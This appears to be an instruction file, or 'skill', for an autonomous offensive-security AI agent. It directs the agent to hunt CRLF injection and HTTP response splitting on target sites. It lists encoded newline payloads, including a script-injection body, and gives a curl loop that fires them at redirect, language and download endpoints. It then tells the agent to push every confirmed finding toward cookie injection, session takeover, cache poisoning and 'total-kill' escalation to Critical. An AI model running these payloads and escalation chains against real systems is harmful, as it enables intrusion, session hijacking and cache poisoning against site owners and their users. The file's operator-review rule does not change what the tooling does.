---
name: hunt-crlf
part: test
description: "Hunt CRLF injection and HTTP response splitting in redirects, headers, filenames, cookies and email fields. Tests raw, double-encoded and unicode newline variants, then proves a new header, cookie or response body with a negative control."
author: Muhammad Arslan Akhtar
license: MIT
platforms: [linux]
---

# hunt-crlf: newline injection

## MISSION
Find a place where user input reaches a header, redirect, filename or mail field without newline normalization. Prove that a newline creates a new header, cookie or response segment, not merely a strange string in the body.

## IRON RULES
1. Test the exact sink: Location, Set-Cookie, Content-Disposition, custom headers, mail headers, log lines.
2. Use a unique marker for the injected header: `X-Crlf-Canary: <random>`.
3. Try raw, percent-encoded, double-encoded and unicode newline forms.
4. A newline in the body is not response splitting. The injected value must change the header block.
5. A 302 with a reflected newline is a lead until the response contains the new header.
6. Test the same parameter in a cacheable endpoint; a split response can poison the cache.
7. Record the raw response bytes; a client that normalizes newlines hides the bug.

## DEPTH CONTRACT
- **L1** parameter reflection in body → **L2** header reflection → **L3** new header or cookie → **L4** response split or cache poison → **L5** downstream impact.
- Exhaustion: every redirect, filename, language, return URL and header-echo endpoint tested with each encoding.
- Re-entry: new endpoint, new proxy, new cache rule, new mail template.

## PAYLOADS
```text
%0d%0aX-Crlf-Canary:%20yes
%0aX-Crlf-Canary:%20yes
%0d%0a%0d%0a<script>alert(1)</script>
%250d%250aX-Crlf-Canary:%20yes
%E5%98%8A%E5%98%8DX-Crlf-Canary:%20yes
%23%0d%0aX-Crlf-Canary:%20yes
```

## PIPELINE
```bash
T=target.tld; O="$HOME/recon/$T"; C="$O/crlf"; mkdir -p "$C"
canary="X-Crlf-$(head -c 4 /dev/urandom | base64 | tr -dc 'a-z0-9')"

for u in "https://$T/redirect?next=https://example.com" "https://$T/?lang=en" "https://$T/download?file=a.txt"; do
  for p in "%0d%0a$canary:%20yes" "%250d%250a$canary:%20yes"; do
    curl -sk -D "$C/headers.txt" -o "$C/body.txt" "${u}${p}" >/dev/null
    grep -qi "$canary" "$C/headers.txt" && echo "HIT $u $p" | tee -a "$C/hits.txt"
  done
done
```

## GATES
| Gate | Signal | Action |
|---|---|---|
| A | newline appears only in body | keep as reflection, test header sink |
| B | header appears but value truncated | try `%0d%0a ` and unicode variants |
| C | proxy normalizes | test direct origin, alternate port, HTTP/1.0 |
| D | cacheable endpoint | test cache key and second identity |
| E | cookie injection | check scope and path; test session fixation |
| F | mail or log sink | test recipient injection and log forging |

## OUTPUT
```
$O/crlf/hits.txt
$O/crlf/headers.txt
$O/crlf/body.txt
```

## EVIDENCE AND FALSE-POSITIVE DISCIPLINE

1. **A finding is a request and a response and a control.** Without the control that rules out the benign explanation, it is a hypothesis.
2. **Label the evidence.** OBSERVED, DERIVED, INFERRED, HYPOTHESIS. Never let an inference inherit the label of an observation.
3. **A 200 is not success.** Parse the body. An error body, a silent discard or an empty list is a failure, and many APIs return 200 with all three.
4. **Minimum proof.** One record plus a count, never a bulk extract, never another tenant's data beyond what proves the class.
5. **No impact, no finding.** If it cannot chain to an asset and cannot demonstrate a consequence, it is a note, and notes do not go in the report.

## INPUTS — collect before you test

This class is not testable from a payload list alone. Gather the material first; a test without it is a guess. Shared map: `docs/FEEDERS.md`.

| Source | Take | Why |
| engine state | `state/params.txt`, `urls/`, `mine/` | the injectable parameter surface |
| vault | `Overview.md`, prior injection findings, `Chains/` | what was tried and what fired |
| JS and source | handlers, route tables, bundles with source maps | where the value is consumed |
| error bodies | full stack traces, verbose errors, DB/ORM hints | the parser and the engine |
| WAF notes | blocked payload log | which filter shape is already known |

If a row is empty, that is the finding: write the gap in the ledger and route it. The vault already knows part of this; read `Targets/<t>/Overview.md` before the bundle, and write the result back through `obsidian-memory` so the next session starts from context, not from zero.

## ROUTING AND BOUNDARY

**This skill owns:** Hunt CRLF injection and HTTP response splitting in redirects, headers, filenames, cookies and email fields.

**It does not:** escalate, chain, prove or report. Those belong to the skills below, and a confirmed result must leave this skill immediately.

| If you need | Load |
|---|---|
| the finding is confirmed and needs to get stronger | `escalation-on-landing` |
| the payload will not land | `exploit-completion` |
| the same shape should be checked elsewhere | `hunt-variant` |
| two findings should combine | `chain-hunt` |
| it needs formal proof | `verification-gate` |
| the campaign needs one path to an asset | `total-kill` |
| too many weak leads to rank | `impact-first` |
| something untested is suspected | `what-did-imiss` |

## AGGRESSION HOOK

A true statement is a waypoint, not a result. An SQL boolean is a waypoint to auth bypass or data. A `7*7` is a waypoint to engine fingerprint, config read, then command execution. A file read is a waypoint to log poisoning, wrapper chains and credentials. Push until the class reaches an asset, or record the exact bar that stops it.

**Escalation handoff:** on any confirmed result, load `escalation-on-landing` and open a ledger row before anything else. If the campaign needs a single path to an asset rather than another finding, load `total-kill`.

**Planner output:** `state/tests/hunt-crlf/results.jsonl`, one row per test with `surface`, `test`, `result`, `confidence`, `next_skill`.


## CONFIRMATION (hard)

A finding is `confirmed` only when all three exist in the same step: the request and response in `raw/`, the `evidence:` path, and a dedup verdict (`distinct | same-root-cause | duplicate`). Otherwise it stays a lead.

## HANDOFF
Cache impact -> `hunt-cache-poison`; cookie/session -> `hunt-session`; mail -> `hunt-email-injection`; report -> `report-director`.
## FILING RULE (hard)
- The agent drafts. The operator files.
- Never submit, send or share the report, an email, a message or a link.
- Prepare the package and stop at READY_FOR_OPERATOR_REVIEW.

## AGGRESSION ENRICHMENT (newline arsenal)
- **Encodings:** raw `%0d%0a`, `%0a`, double-encode `%250d%250a`, unicode `%e5%98%8a%e5%98%8d`, `
` in JSON.
- **Sinks:** redirect `Location`, `Set-Cookie`, header echo, filename in `Content-Disposition`, email subject/body, log.
- **Proof:** a NEW header/cookie line with a controlled value, with a negative control without the payload.
| Gate | Signal | Action |
|---|---|---|
| injected header appears | split confirmed | attempt cookie/redirect |
| only single newline | header still works | escalate sink |
| encoded filtering | try double/unicode | keep |

## RECURSIVE HUB LOOP
Each sink -> row -> `aiyzen-hub feed`; re-read leads before the next sink. A cookie-set or redirect split chains to session `hunt-ato`.

## HANDOFF (mandatory)

1. **Hub / Obsidian (auto-synced)** - the hub must reflect this skill's result before you yield. Run `python3 "${AIYZEN_ROOT:-$( [ -d $HOME/arsenal-skills/scripts ] && echo $HOME/arsenal-skills || echo $HOME/.aiyzen )}"/scripts/skill_sync.py --target <t>` (the `vault-autosync` plugin also runs it on stop/session-idle, so it updates without being told). It writes the node to [[Work Hub]] and [[Targets/<target>/...]] with provenance (source + evidence). If a run ends without this, the NEXT skill's start gate `vault_guard.py` fails with an ERROR and a HINT to run skill_sync.
2. **AIYZEN-HUB (auto: full VAULT-TREE feed, ALL backends)** - before yielding run `aiyzen-hub feed <t>` (fallback `python3 "${AIYZEN_ROOT:-$( [ -d $HOME/arsenal-skills/scripts ] && echo $HOME/arsenal-skills || echo $HOME/.aiyzen )}"/scripts/hub_all.py --target <t>`). It aggregates this skill's output into `state/leads.jsonl` + [[Targets/<target>/Leads Hub]] and mirrors the FULL vault TREE (dirs + every note) to EVERY hub: PRIMARY = Obsidian vault + SilverBullet desktop (space = same vault, zero-copy) + SilverBullet web mirror; MIRRORS = SiYuan doc tree, Trilium tree; plus Neo4j ingest+paths, hub app, HackMap - so each one can build its own nodes and interconnect. The feed is IDEMPOTENT: it reuses the existing notebook/parent/note set and rebuilds children, never appends duplicates. Every 5 test rounds the loop re-runs it. No lead stays only in chat.
**MANDATORY on every run (any session, after any restart):** DISK-FIRST - write `state/tests/<skill>/report.md` + `report.json` + `raw/` BEFORE feeding; every download goes to disk. LOOP - in a category loop call `category_loop.py next/advance`; a silent/failed subagent = round zero (rerun on another free model). MONITOR - after each landing run `loop_monitor.py --target <t>` (exit 1 = anomaly + hint) and `lead_categorizer.py --target <t>` for new leads. DIRECTION - persist every verdict/gate/next lever with `direction_note.py --target <t> "<note>"` (vault Direction.md) and link leads via `--lead <id>`. ESCALATE - total-kill standard: keep every finding open until Critical/P1; Medium/Low are unfinished. A close needs two different-premise loops + a named gate; quality over quantity (one proven Critical over ten Mediums); set `total_kill: true` in findings.jsonl only when proven; log every attempt with `escalation_log.py` (premise/test/result/gate) or it did not happen. TOP - read `Brain/TOP.md` (or `hub_store.py --top`) first: ranked findings, escalation gaps, chains, coverage; ADVISOR - operator-invoked only: run `aiyzen advisor --project <task dir>` when the operator asks, then consume its .json actionable_leads; never auto-launch or daemonize it. SUBQ COUNCIL - the hourly subq-council tick (Savant 1.4 full-snapshot survey + Snap 1.3 top-10 decision) reads this handoff's hub/brain/state; on the operator's `subq tick` or the hourly automation run `scripts/subq_sync.py --project <dir>` (no-op when the snapshot hash is unchanged, `--now` forces). BRAIN - run `hub_feeder.py --target <t> --ensure` (starts the background DB feeder) then `--once` to sync now; the per-project DB lives inside the vault (`<vault>/Brain/hub.kuzu` + `hub.duckdb`) and auto-derives findings, escalation gaps, blast radius, chain candidates, coverage gaps and what-did-i-miss notes.
3. **Next owner** - `escalation-on-landing` has FULL read access to the whole campaign directory (`state/`, `urls/`, `mine/`, `recon/`, `findings/`, `audit/`, evidence) AND the AIYZEN-HUB state (`state/leads.jsonl`, `state/lead_graph.json`, `state/neo4j_paths.json`, [[Targets/<target>/Leads Hub]]) before it starts - never a slice. Fallback owner is `campaign-autopilot` if the primary cannot run; route on the typed row (`next_skill`).
